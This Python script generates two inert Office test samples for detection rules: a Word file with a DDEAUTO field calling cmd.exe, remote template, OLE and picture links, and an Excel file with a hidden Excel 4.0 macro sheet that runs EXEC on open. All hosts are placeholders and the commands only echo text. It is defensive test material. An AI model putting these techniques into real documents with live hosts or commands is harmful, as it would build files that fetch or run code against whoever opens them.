#!/usr/bin/env python3
# scripts/misc/generate_ooxml_threat_examples.py — inert OOXML samples for
# the rules that read document XML (relationships, field codes, Excel 4.0
# macro sheets):
#
#   examples/office/ooxml-attack-surface.docx
#       DDEAUTO field, remote INCLUDEPICTURE, remote template, remote
#       linked OLE object, remote image.
#   examples/office/xlm-macro.xlsm
#       Excel 4.0 macro sheet with Auto_Open → EXEC, and a WEBSERVICE
#       formula on a worksheet.
#
# Parts are deflated like files Office saves, so YARA sees them only
# through the decompressed-parts input (src/container-yara.js). Nothing
# here runs: the hosts are .invalid / documentation ranges.
#
# Run from the repo root:
#     python scripts/misc/generate_ooxml_threat_examples.py
import io, pathlib, sys, zipfile

ROOT = pathlib.Path(__file__).resolve().parent.parent.parent
OUT = ROOT / 'examples' / 'office'
R = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships'
PKG = 'http://schemas.openxmlformats.org/package/2006/relationships'


def _zip(path: pathlib.Path, parts) -> None:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, 'w') as zf:
        for name, data in parts:
            zi = zipfile.ZipInfo(name, date_time=(1980, 1, 1, 0, 0, 0))
            zi.compress_type = zipfile.ZIP_DEFLATED
            zf.writestr(zi, data.encode('utf-8'))
    path.write_bytes(buf.getvalue())
    sys.stdout.write(f'Wrote {path}  ({len(buf.getvalue())} bytes)\n')


DOCX = [
    ('[Content_Types].xml', '''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
  <Override PartName="/word/settings.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml"/>
</Types>
'''),
    ('_rels/.rels', f'''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="{PKG}">
  <Relationship Id="rId1" Type="{R}/officeDocument" Target="word/document.xml"/>
</Relationships>
'''),
    ('word/_rels/document.xml.rels', f'''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="{PKG}">
  <Relationship Id="rId1" Type="{R}/settings" Target="settings.xml"/>
  <Relationship Id="rId2" Type="{R}/hyperlink" Target="https://example.com/help" TargetMode="External"/>
  <Relationship Id="rId3" Type="{R}/oleObject" Target="http://payload.example.invalid/doc.rtf" TargetMode="External"/>
  <Relationship Id="rId4" Type="{R}/image" Target="\\\\203.0.113.7\\share\\logo.png" TargetMode="External"/>
</Relationships>
'''),
    ('word/_rels/settings.xml.rels', f'''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="{PKG}">
  <Relationship Id="rId1" Type="{R}/attachedTemplate" Target="https://templates.example.invalid/invoice.dotm" TargetMode="External"/>
</Relationships>
'''),
    ('word/settings.xml', '''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <w:attachedTemplate r:id="rId1"/>
</w:settings>
'''),
    ('word/document.xml', '''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p><w:r><w:t>Loupe sample: document features that fetch or run things on open. Inert.</w:t></w:r></w:p>
    <w:p>
      <w:r><w:fldChar w:fldCharType="begin"/></w:r>
      <w:r><w:instrText xml:space="preserve"> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k echo loupe-sample" </w:instrText></w:r>
      <w:r><w:fldChar w:fldCharType="end"/></w:r>
    </w:p>
    <w:p>
      <w:r><w:fldChar w:fldCharType="begin"/></w:r>
      <w:r><w:instrText xml:space="preserve"> INCLUDEPICTURE "https://track.example.invalid/p.png" \\* MERGEFORMATINET </w:instrText></w:r>
      <w:r><w:fldChar w:fldCharType="end"/></w:r>
    </w:p>
  </w:body>
</w:document>
'''),
]

XLSM = [
    ('[Content_Types].xml', '''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/xl/workbook.xml" ContentType="application/vnd.ms-excel.sheet.macroEnabled.main+xml"/>
  <Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>
  <Override PartName="/xl/macrosheets/sheet1.xml" ContentType="application/vnd.ms-excel.macrosheet+xml"/>
</Types>
'''),
    ('_rels/.rels', f'''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="{PKG}">
  <Relationship Id="rId1" Type="{R}/officeDocument" Target="xl/workbook.xml"/>
</Relationships>
'''),
    ('xl/_rels/workbook.xml.rels', f'''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="{PKG}">
  <Relationship Id="rId1" Type="{R}/worksheet" Target="worksheets/sheet1.xml"/>
  <Relationship Id="rId2" Type="http://schemas.microsoft.com/office/2006/relationships/xlMacrosheet" Target="macrosheets/sheet1.xml"/>
</Relationships>
'''),
    ('xl/workbook.xml', '''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <sheets>
    <sheet name="Sheet1" sheetId="1" r:id="rId1"/>
    <sheet name="Macro1" sheetId="2" state="veryHidden" r:id="rId2"/>
  </sheets>
  <definedNames>
    <definedName name="_xlnm.Auto_Open" hidden="1">Macro1!$A$1</definedName>
  </definedNames>
</workbook>
'''),
    ('xl/worksheets/sheet1.xml', '''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <sheetData>
    <row r="1"><c r="A1" t="str"><f>WEBSERVICE("https://data.example.invalid/q")</f><v></v></c></row>
  </sheetData>
</worksheet>
'''),
    ('xl/macrosheets/sheet1.xml', '''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<xm:macrosheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:xm="http://schemas.microsoft.com/office/excel/2006/main">
  <sheetData>
    <row r="1"><c r="A1"><f>EXEC("cmd.exe /c echo loupe-sample")</f></c></row>
    <row r="2"><c r="A2"><f>HALT()</f></c></row>
  </sheetData>
</xm:macrosheet>
'''),
]


def main() -> None:
    OUT.mkdir(parents=True, exist_ok=True)
    _zip(OUT / 'ooxml-attack-surface.docx', DOCX)
    _zip(OUT / 'xlm-macro.xlsm', XLSM)


if __name__ == '__main__':
    main()
